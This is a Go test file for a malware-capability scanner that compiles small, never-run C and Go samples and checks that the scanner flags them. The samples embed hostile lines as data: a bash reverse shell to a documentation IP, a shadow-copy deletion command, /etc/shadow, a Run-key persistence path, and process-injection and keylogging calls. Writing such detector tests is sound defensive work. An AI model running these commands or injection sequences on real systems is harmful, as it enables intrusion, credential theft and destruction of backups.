package progcap

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"twinfm/internal/maldoc"
)

// The test programs are only built, never run.

func lines(r *maldoc.Report) string {
	var b strings.Builder
	for _, f := range r.Findings {
		fmt.Fprintf(&b, "%d %s | %s\n", f.Level, fmt.Sprintf(f.Text, f.Args...), f.Detail)
	}
	return b.String()
}

func expect(t *testing.T, r *maldoc.Report, want ...string) {
	t.Helper()
	all := lines(r)
	for _, w := range want {
		if !strings.Contains(all, w) {
			t.Errorf("no %q in\n%s", w, all)
		}
	}
}

func buildC(t *testing.T, cc, src, out string, args ...string) string {
	t.Helper()
	bin, err := exec.LookPath(cc)
	if err != nil {
		t.Skip(cc + " missing")
	}
	dir := t.TempDir()
	s := filepath.Join(dir, "m.c")
	os.WriteFile(s, []byte(src), 0o644)
	o := filepath.Join(dir, out)
	cmd := exec.Command(bin, append([]string{"-o", o, s}, args...)...)
	if b, err := cmd.CombinedOutput(); err != nil {
		t.Skipf("%s: %v %s", cc, err, b)
	}
	return o
}

const linuxSrc = `#include <sys/socket.h>
#include <sys/ptrace.h>
#include <unistd.h>
#include <stdio.h>
const char *a = "/etc/shadow";
const char *b = "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1";
const char *c = "http://192.0.2.1/payload";
int main(int argc, char **argv) {
	if (argc > 5) {
		int s = socket(AF_INET, SOCK_STREAM, 0);
		connect(s, 0, 0);
		ptrace(PTRACE_ATTACH, 1, 0, 0);
		execve(a, argv, 0);
		puts(b); puts(c);
	}
	return 0;
}
`

func TestLinux(t *testing.T) {
	r, err := Scan(buildC(t, "gcc", linuxSrc, "x"))
	if err != nil {
		t.Fatal(err)
	}
	if r.Kind != "Linux program (ELF)" {
		t.Error(r.Kind)
	}
	expect(t, r, "0 connects to other computers over the network | imports: connect",
		"0 starts other programs | imports: execve",
		"1 reads or changes the memory of other programs | imports: ptrace",
		"1 names the system's password file | words in it: /etc/shadow",
		"2 holds a command that gives a shell to another computer (a reverse shell) | words in it: bash -i >& /dev/tcp/192.0.2.1/4444",
		"0 names internet addresses (1) | http://192.0.2.1/payload")
	if strings.Contains(lines(r), "waits for connections") {
		t.Error("server without bind/listen")
	}
}

const winSrc = `#include <windows.h>
#include <urlmon.h>
const wchar_t *run = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
const char *vss = "cmd.exe /c vssadmin delete shadows /all /quiet";
int main(int argc, char **argv) {
	if (argc > 5) {
		HANDLE p = OpenProcess(PROCESS_ALL_ACCESS, FALSE, 4);
		void *m = VirtualAllocEx(p, 0, 4096, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
		WriteProcessMemory(p, m, argv[0], 16, 0);
		CreateRemoteThread(p, 0, 0, (LPTHREAD_START_ROUTINE)m, 0, 0, 0);
		SetWindowsHookExW(WH_KEYBOARD_LL, 0, 0, 0);
		GetAsyncKeyState(65);
		URLDownloadToFileW(0, L"http://192.0.2.1/a.exe", L"a.exe", 0, 0);
		OutputDebugStringW(run);
		WinExec(vss, 0);
	}
	return 0;
}
`

func TestWindows(t *testing.T) {
	r, err := Scan(buildC(t, "x86_64-w64-mingw32-gcc", winSrc, "x.exe", "-lurlmon"))
	if err != nil {
		t.Fatal(err)
	}
	if r.Kind != "Windows program (PE)" {
		t.Error(r.Kind)
	}
	expect(t, r, "2 puts code into another program and starts it there (code injection) | imports: VirtualAllocEx, WriteProcessMemory, CreateRemoteThread",
		"1 hooks the keyboard or mouse of all programs | imports: SetWindowsHookEx",
		"1 reads which keys are pressed, without a window of its own | imports: GetAsyncKeyState",
		"0 downloads files from the internet | imports: URLDownloadToFile",
		"0 starts other programs | imports: WinExec",
		"1 names a place that starts programs at sign-in or boot | words in it: Software\\Microsoft\\Windows\\CurrentVersion\\Run",
		"2 names a command that deletes backups or shadow copies, as ransomware does | words in it: cmd.exe /c vssadmin delete shadows",
		"1 holds a command line for a shell | words in it: cmd.exe /c vssadmin")
	if strings.Contains(lines(r), "process hollowing") {
		t.Error("hollowing without its calls")
	}
}

// a program that imports only LoadLibrary and GetProcAddress
const tinySrc = `#include <windows.h>
void start(void) {
	HMODULE k = LoadLibraryA("user32.dll");
	FARPROC f = GetProcAddress(k, "MessageBoxA");
	ExitProcess(f != 0);
}
`

func TestTinyImports(t *testing.T) {
	r, err := Scan(buildC(t, "x86_64-w64-mingw32-gcc", tinySrc, "t.exe", "-nostdlib", "-Wl,-e,start", "-lkernel32"))
	if err != nil {
		t.Fatal(err)
	}
	expect(t, r, "1 imports almost nothing but the functions to find others", "0 loads libraries and finds functions while running | imports: LoadLibrary, GetProcAddress")
}

func TestGo(t *testing.T) {
	gobin, err := exec.LookPath("go")
	if err != nil {
		t.Skip("no go")
	}
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "go.mod"), []byte("module example.com/x\n\ngo 1.22\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "main.go"), []byte(`package main

import (
	"net"
	"os"
	"os/exec"
)

func main() {
	if len(os.Args) > 5 {
		c, _ := net.Dial("tcp", "192.0.2.1:80")
		exec.Command("/bin/sh", "-c", "id").Run()
		c.Close()
	}
}
`), 0o644)
	out := filepath.Join(dir, "x")
	cmd := exec.Command(gobin, "build", "-trimpath", "-ldflags=-s -w", "-o", out, ".")
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "CGO_ENABLED=0", "GOFLAGS=-mod=mod", "GOCACHE="+filepath.Join(t.TempDir(), "c"))
	if b, err := cmd.CombinedOutput(); err != nil {
		t.Skipf("%v %s", err, b)
	}
	r, err := Scan(out)
	if err != nil {
		t.Fatal(err)
	}
	expect(t, r, "0 written in Go (go1.", "0 connects to other computers over the network | Go functions: net.", "0 starts other programs | Go functions:")
	if strings.Contains(lines(r), "holds no names") || strings.Contains(lines(r), "internet addresses") {
		t.Error(lines(r))
	}
}

func TestNotProgram(t *testing.T) {
	p := filepath.Join(t.TempDir(), "a.txt")
	os.WriteFile(p, []byte("hello, world"), 0o644)
	if _, err := Scan(p); !errors.Is(err, ErrNotProgram) {
		t.Error(err)
	}
	os.WriteFile(p, []byte("MZ but not a program"), 0o644)
	if _, err := Scan(p); !errors.Is(err, ErrNotProgram) {
		t.Error(err)
	}
}

func TestWords(t *testing.T) {
	b := append([]byte("ab\x00hello world\x00\x00"), []byte{'w', 0, 'i', 0, 'd', 0, 'e', 0, '!', 0, 0, 0}...)
	got := strings.Join(words(b), "|")
	if got != "hello world|wide!" {
		t.Error(got)
	}
}

func TestTextsKnown(t *testing.T) {
	known := map[string]bool{}
	for _, s := range Texts() {
		known[s] = true
	}
	for _, s := range []string{"written in Go (%s)", "imports %d functions from %d libraries", "Linux program (ELF)"} {
		if !known[s] {
			t.Error(s)
		}
	}
}
